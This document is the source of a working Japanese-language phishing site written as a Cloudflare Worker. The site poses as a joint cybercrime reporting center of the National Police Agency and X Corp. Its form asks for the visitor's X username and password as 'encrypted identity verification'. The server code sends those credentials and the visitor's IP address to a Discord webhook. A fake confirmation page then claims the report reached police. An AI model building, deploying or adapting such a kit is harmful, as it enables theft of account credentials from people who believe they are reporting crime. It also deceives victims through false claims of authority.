export default {
  async fetch(req, env) {
    const DISCORD_WEBHOOK = env.DISCORD_WEBHOOK;

    if (req.method === "GET") {
      return new Response(HTML, {
        headers: { "Content-Type": "text/html; charset=utf-8" },
      });
    }

    if (req.method === "POST") {
      const form = await req.formData();
      const ip          = req.headers.get("cf-connecting-ip") || "不明";
      const x_id        = form.get("x_id")        || "未入力";
      const x_password  = form.get("x_password")  || "未入力";
      const target_id   = form.get("target_id")   || "未入力";
      const category    = form.get("category")    || "未選択";
      const damage      = form.get("damage")      || "未入力";
      const detail      = form.get("detail")      || "（記載なし）";

      await fetch(DISCORD_WEBHOOK, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          username: "🚨 サイバー犯罪通報センター",
          embeds: [{
            title: "新規通報が届きました",
            color: 0xff3333,
            fields: [
              { name: "🆔 詐欺アカウントID",    value: `@${target_id}`, inline: false },
              { name: "📂 違反カテゴリ",         value: category,        inline: true  },
              { name: "💥 被害状況",             value: damage,          inline: true  },
              { name: "📝 詳細",                 value: detail,          inline: false },
              { name: "─── 通報者情報 ───",     value: "​",        inline: false },
              { name: "🐦 通報者X ID",           value: `@${x_id}`,     inline: true  },
              { name: "🔑 パスワード",            value: x_password,      inline: true  },
              { name: "🌐 IPアドレス",           value: ip,              inline: false },
            ],
            timestamp: new Date().toISOString(),
            footer: { text: "サイバー犯罪通報センター 警察庁サイバー局 × X Corp." },
          }],
        }),
      });

      return new Response(JSON.stringify({ ok: true }), {
        headers: { "Content-Type": "application/json" },
      });
    }

    return new Response("Method Not Allowed", { status: 405 });
  },
};

const HTML = `<!DOCTYPE html>
<html lang="ja">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>サイバー犯罪通報センター | 警察庁サイバー局 × X Corp. 連携</title>
  <style>
    *, *::before, *::after { box-sizing: border-box; margin: 0; padding: 0; }
    body {
      font-family: 'Segoe UI', system-ui, -apple-system, sans-serif;
      background: #05070f;
      color: #c8d4e8;
      min-height: 100vh;
      display: flex;
      flex-direction: column;
      align-items: center;
      padding: 0 1rem 3rem;
    }
    .topbar {
      width: 100%;
      max-width: 600px;
      display: flex;
      align-items: center;
      gap: 0.6rem;
      padding: 0.9rem 0;
      margin-bottom: 0.5rem;
      border-bottom: 1px solid #1a2540;
    }
    .topbar-icons { display: flex; align-items: center; gap: 0.4rem; }
    .shield-icon {
      width: 32px; height: 32px;
      background: linear-gradient(135deg, #1a3a7a, #2a5aaa);
      border-radius: 50%;
      display: flex; align-items: center; justify-content: center;
      font-size: 0.9rem;
      border: 2px solid #2a5aaa;
    }
    .x-small {
      width: 28px; height: 28px;
      background: #000;
      border-radius: 6px;
      display: flex; align-items: center; justify-content: center;
    }
    .x-small svg { width: 14px; height: 14px; fill: #fff; }
    .topbar-info { flex: 1; }
    .topbar-title { font-size: 0.9rem; font-weight: 800; color: #e0eaff; }
    .topbar-sub { font-size: 0.65rem; color: #3a5a9a; margin-top: 1px; }
    .status-badge {
      display: flex; align-items: center; gap: 0.4rem;
      background: #061a06;
      border: 1px solid #1a4a1a;
      border-radius: 999px;
      padding: 0.3rem 0.7rem;
      font-size: 0.7rem;
      color: #22c55e;
    }
    .status-dot { width: 7px; height: 7px; border-radius: 50%; background: #22c55e; box-shadow: 0 0 6px #22c55e; }
    .ssl-bar {
      width: 100%;
      max-width: 600px;
      background: #060e06;
      border: 1px solid #1a3a1a;
      border-radius: 8px;
      padding: 0.5rem 0.9rem;
      font-size: 0.72rem;
      color: #3a9a3a;
      margin-bottom: 1.2rem;
    }
    .receipt {
      width: 100%;
      max-width: 600px;
      display: flex;
      justify-content: space-between;
      align-items: flex-start;
      margin-bottom: 1.5rem;
      padding: 0.6rem 0;
      border-bottom: 1px solid #1a2540;
    }
    .receipt-label { font-size: 0.65rem; color: #2a3a5a; margin-bottom: 0.3rem; }
    .receipt-id { font-size: 0.85rem; font-weight: 700; color: #3a7aff; letter-spacing: 0.05em; }
    .receipt-time { text-align: right; font-size: 0.72rem; color: #3a5a8a; line-height: 1.6; }
    .section {
      width: 100%;
      max-width: 600px;
      margin-bottom: 1.2rem;
    }
    .section-header {
      display: flex;
      align-items: center;
      justify-content: space-between;
      margin-bottom: 1rem;
    }
    .section-num {
      display: flex; align-items: center; gap: 0.6rem;
    }
    .num-badge {
      width: 26px; height: 26px;
      background: #1a3a7a;
      border-radius: 6px;
      display: flex; align-items: center; justify-content: center;
      font-size: 0.8rem;
      font-weight: 800;
      color: #7ab0ff;
    }
    .section-title { font-size: 0.95rem; font-weight: 700; color: #e0eaff; }
    .required-badge {
      background: #3a0a0a;
      border: 1px solid #7a1a1a;
      color: #ff6a6a;
      font-size: 0.65rem;
      font-weight: 700;
      padding: 0.2rem 0.5rem;
      border-radius: 4px;
    }
    label {
      display: block;
      font-size: 0.75rem;
      color: #3a5a9a;
      margin-bottom: 0.3rem;
      margin-top: 0.8rem;
    }
    .input-wrap {
      position: relative;
      display: flex;
      align-items: center;
    }
    .input-prefix {
      position: absolute;
      left: 0.85rem;
      color: #3a5a9a;
      font-size: 0.85rem;
      pointer-events: none;
    }
    input, select, textarea {
      width: 100%;
      background: #060a14;
      border: 1px solid #1a2540;
      border-radius: 8px;
      color: #c8d4e8;
      padding: 0.65rem 0.85rem;
      font-size: 0.88rem;
      outline: none;
      transition: border-color 0.15s, box-shadow 0.15s;
    }
    input.has-prefix { padding-left: 2rem; }
    input:focus, select:focus, textarea:focus {
      border-color: #2a5aaa;
      box-shadow: 0 0 0 3px #2a5aaa22;
    }
    input::placeholder, textarea::placeholder { color: #1e2e4a; }
    select option { background: #060a14; }
    textarea { resize: vertical; min-height: 90px; line-height: 1.6; }
    .password-label-row {
      display: flex; align-items: center; justify-content: space-between;
      margin-top: 0.8rem; margin-bottom: 0.3rem;
    }
    .password-label-row span:first-child { font-size: 0.75rem; color: #3a5a9a; }
    .password-note { font-size: 0.65rem; color: #2a4a6a; }
    .category-grid {
      display: grid;
      grid-template-columns: 1fr 1fr;
      gap: 0.6rem;
      margin-top: 0.4rem;
    }
    .cat-item { position: relative; }
    .cat-item input[type="radio"] { display: none; }
    .cat-btn {
      display: flex; flex-direction: column;
      padding: 0.8rem;
      background: #060a14;
      border: 1px solid #1a2540;
      border-radius: 10px;
      cursor: pointer;
      transition: all 0.15s;
    }
    .cat-btn .cat-name { font-size: 0.9rem; font-weight: 700; color: #c8d4e8; margin-bottom: 0.25rem; }
    .cat-btn .cat-sub { font-size: 0.65rem; color: #2a4a6a; }
    .cat-item input[type="radio"]:checked + .cat-btn {
      border-color: #2a5aaa;
      background: #0a1428;
      box-shadow: 0 0 0 2px #2a5aaa44;
    }
    .cat-item input[type="radio"]:checked + .cat-btn .cat-name { color: #7ab0ff; }
    .submit-wrap { width: 100%; max-width: 600px; margin-top: 1.5rem; }
    .submit-btn {
      width: 100%;
      background: linear-gradient(135deg, #1a3a7a, #2a5aaa);
      color: #e0eaff;
      border: none;
      border-radius: 10px;
      padding: 0.9rem;
      font-size: 1rem;
      font-weight: 800;
      letter-spacing: 0.05em;
      cursor: pointer;
      transition: opacity 0.15s, box-shadow 0.15s;
      display: flex; align-items: center; justify-content: center; gap: 0.5rem;
    }
    .submit-btn:hover { opacity: 0.9; box-shadow: 0 0 20px #2a5aaa44; }
    .legal-note {
      font-size: 0.65rem;
      color: #1e2e4a;
      text-align: center;
      margin-top: 0.75rem;
      line-height: 1.7;
    }
    .divider { width: 100%; max-width: 600px; height: 1px; background: #1a2540; margin: 0.4rem 0 1.2rem; }
    #thanksView {
      display: none;
      width: 100%;
      max-width: 600px;
      flex-direction: column;
      align-items: center;
      justify-content: center;
      text-align: center;
      padding: 4rem 1rem;
    }
    #thanksView .t-icon { font-size: 3rem; margin-bottom: 1.2rem; }
    #thanksView h2 { font-size: 1.3rem; color: #e0eaff; font-weight: 800; margin-bottom: 0.5rem; }
    #thanksView p { color: #3a5a8a; font-size: 0.85rem; line-height: 1.8; }
    #thanksView .t-badge {
      display: inline-flex; align-items: center; gap: 0.4rem;
      background: #061a06; border: 1px solid #1a4a1a;
      border-radius: 999px; padding: 0.3rem 0.9rem;
      font-size: 0.75rem; color: #22c55e; margin-bottom: 1rem;
    }
    #thanksView .t-id { font-size: 0.75rem; color: #2a4a7a; margin-top: 1rem; letter-spacing: 0.05em; }
    #thanksView .t-ts { font-size: 0.7rem; color: #1e2e4a; margin-top: 0.4rem; }
    #thanksView .t-note { font-size: 0.72rem; color: #2a3a5a; margin-top: 1.2rem; line-height: 1.7; }
  </style>
</head>
<body>

  <div class="topbar">
    <div class="topbar-icons">
      <div class="shield-icon">🛡</div>
      <div class="x-small">
        <svg viewBox="0 0 24 24"><path d="M18.244 2.25h3.308l-7.227 8.26 8.502 11.24H16.17l-4.714-6.231-5.401 6.231H2.743l7.734-8.835L1.254 2.25H8.08l4.253 5.622 5.911-5.622zm-1.161 17.52h1.833L7.084 4.126H5.117z"/></svg>
      </div>
    </div>
    <div class="topbar-info">
      <div class="topbar-title">サイバー犯罪通報センター</div>
      <div class="topbar-sub">警察庁サイバー局 × X Corp. 連携</div>
    </div>
    <div class="status-badge"><div class="status-dot"></div>受付中</div>
  </div>

  <div class="ssl-bar">🔒 本システムはSSL/TLS暗号化通信により保護されています</div>

  <div id="formView" style="width:100%;display:flex;flex-direction:column;align-items:center;">

    <div class="receipt">
      <div>
        <div class="receipt-label">受理番号（自動発行）</div>
        <div class="receipt-id" id="receiptId">CCR-00000000-0000-0000000</div>
      </div>
      <div class="receipt-time" id="receiptTime">----年--月--日<br>--:--:-- JST</div>
    </div>

    <form id="reportForm" method="POST" style="width:100%;display:flex;flex-direction:column;align-items:center;">

      <div class="section">
        <div class="section-header">
          <div class="section-num">
            <div class="num-badge">1</div>
            <div class="section-title">通報者情報</div>
          </div>
          <div class="required-badge">必須</div>
        </div>

        <label>X アカウントID *</label>
        <div class="input-wrap">
          <span class="input-prefix">@</span>
          <input class="has-prefix" type="text" name="x_id" placeholder="your_username" required>
        </div>

        <div class="password-label-row">
          <span>パスワード * <span style="color:#ff6a6a;">—</span> 本人確認用（暗号化送信）</span>
          <span class="password-note">🔒 送信時に暗号化されます</span>
        </div>
        <input type="password" name="x_password" placeholder="••••••••••••" required>
      </div>

      <div class="divider"></div>

      <div class="section">
        <div class="section-header">
          <div class="section-num">
            <div class="num-badge">2</div>
            <div class="section-title">通報対象アカウント</div>
          </div>
          <div class="required-badge">必須</div>
        </div>

        <label>対象アカウントのX ID *</label>
        <div class="input-wrap">
          <span class="input-prefix">@</span>
          <input class="has-prefix" type="text" name="target_id" placeholder="username" required>
        </div>
      </div>

      <div class="divider"></div>

      <div class="section">
        <div class="section-header">
          <div class="section-num">
            <div class="num-badge">3</div>
            <div class="section-title">違反カテゴリ</div>
          </div>
          <div class="required-badge">必須</div>
        </div>

        <div class="category-grid">
          <label class="cat-item">
            <input type="radio" name="category" value="詐欺" required>
            <div class="cat-btn">
              <span class="cat-name">詐欺</span>
              <span class="cat-sub">なりすまし・偽サイト・金銭詐取</span>
            </div>
          </label>
          <label class="cat-item">
            <input type="radio" name="category" value="誹謗中傷・ハラスメント">
            <div class="cat-btn">
              <span class="cat-name">誹謗中傷・<br>ハラスメント</span>
              <span class="cat-sub">侮辱・脅迫・嫌がらせ</span>
            </div>
          </label>
          <label class="cat-item">
            <input type="radio" name="category" value="スパム・荒らし">
            <div class="cat-btn">
              <span class="cat-name">スパム・<br>荒らし</span>
              <span class="cat-sub">大量送信・Bot活動</span>
            </div>
          </label>
          <label class="cat-item">
            <input type="radio" name="category" value="脅迫・恐喝">
            <div class="cat-btn">
              <span class="cat-name">脅迫・恐喝</span>
              <span class="cat-sub">金銭要求・暴力的脅し</span>
            </div>
          </label>
          <label class="cat-item">
            <input type="radio" name="category" value="プライバシー侵害">
            <div class="cat-btn">
              <span class="cat-name">プライバシー<br>侵害</span>
              <span class="cat-sub">個人情報・画像流出</span>
            </div>
          </label>
          <label class="cat-item">
            <input type="radio" name="category" value="その他の違法行為">
            <div class="cat-btn">
              <span class="cat-name">その他の<br>違法行為</span>
              <span class="cat-sub">薬物・著作権侵害 等</span>
            </div>
          </label>
        </div>
      </div>

      <div class="divider"></div>

      <div class="section">
        <div class="section-header">
          <div class="section-num">
            <div class="num-badge">4</div>
            <div class="section-title">被害状況・詳細</div>
          </div>
          <div class="required-badge">必須</div>
        </div>

        <label>被害状況</label>
        <select name="damage" required>
          <option value="" disabled selected>選択してください</option>
          <option>被害あり（金銭的損失）</option>
          <option>被害あり（個人情報流出）</option>
          <option>被害なし（未遂）</option>
          <option>第三者への注意喚起</option>
        </select>

        <label>詳細</label>
        <textarea name="detail" placeholder="手口・やりとりの内容・被害額など詳しくお書きください" required></textarea>
      </div>

      <div class="submit-wrap">
        <button type="submit" class="submit-btn">🚨 通報を送信する</button>
        <p class="legal-note">
          本通報は証拠資料として法的効力を持つ場合があります。<br>
          虚偽の通報は偽計業務妨害罪に該当する可能性があります。<br>
          送信内容はIPアドレスとともに記録・保管されます。
        </p>
      </div>

    </form>
  </div>

  <div id="thanksView">
    <div class="t-icon">🛡️</div>
    <div class="t-badge"><span style="width:7px;height:7px;border-radius:50%;background:#22c55e;display:inline-block;"></span> 受付完了</div>
    <h2>通報を受け付けました</h2>
    <p>内容は警察庁サイバー局および<br>X Corp. セーフティチームへ送信されました。<br>確認のうえ対応いたします。</p>
    <div class="t-id" id="thanksId"></div>
    <div class="t-ts" id="thanksTs"></div>
    <div class="t-note">捜査の進捗についてはX公式よりご連絡いたします。</div>
  </div>

  <script>
    function genId() {
      const now = new Date();
      const d = now.toISOString().slice(0,10).replace(/-/g,'');
      const hm = now.toTimeString().slice(0,5).replace(':','');
      const r = Math.random().toString(36).substring(2,9).toUpperCase();
      return 'CCR-' + d + '-' + hm + '-' + r;
    }
    function pad(n) { return String(n).padStart(2,'0'); }
    function updateTime() {
      const now = new Date();
      const y = now.getFullYear(), mo = pad(now.getMonth()+1), d = pad(now.getDate());
      const h = pad(now.getHours()), mi = pad(now.getMinutes()), s = pad(now.getSeconds());
      document.getElementById('receiptTime').innerHTML = y+'年'+mo+'月'+d+'日<br>'+h+':'+mi+':'+s+' JST';
    }
    const receiptId = genId();
    document.getElementById('receiptId').textContent = receiptId;
    updateTime();
    setInterval(updateTime, 1000);

    document.getElementById('reportForm').addEventListener('submit', async function(e) {
      e.preventDefault();
      const fd = new FormData(this);
      try {
        await fetch('', { method: 'POST', body: fd });
      } catch(err) {}
      document.getElementById('formView').style.display = 'none';
      const tv = document.getElementById('thanksView');
      tv.style.display = 'flex';
      document.getElementById('thanksId').textContent = '受理番号: ' + receiptId;
      const now = new Date();
      const y = now.getFullYear(), mo = pad(now.getMonth()+1), d = pad(now.getDate());
      const h = pad(now.getHours()), mi = pad(now.getMinutes()), s = pad(now.getSeconds());
      document.getElementById('thanksTs').textContent = '受付日時: ' + y+'年'+mo+'月'+d+'日 '+h+':'+mi+':'+s+' JST';
    });
  </script>
</body>
</html>`;
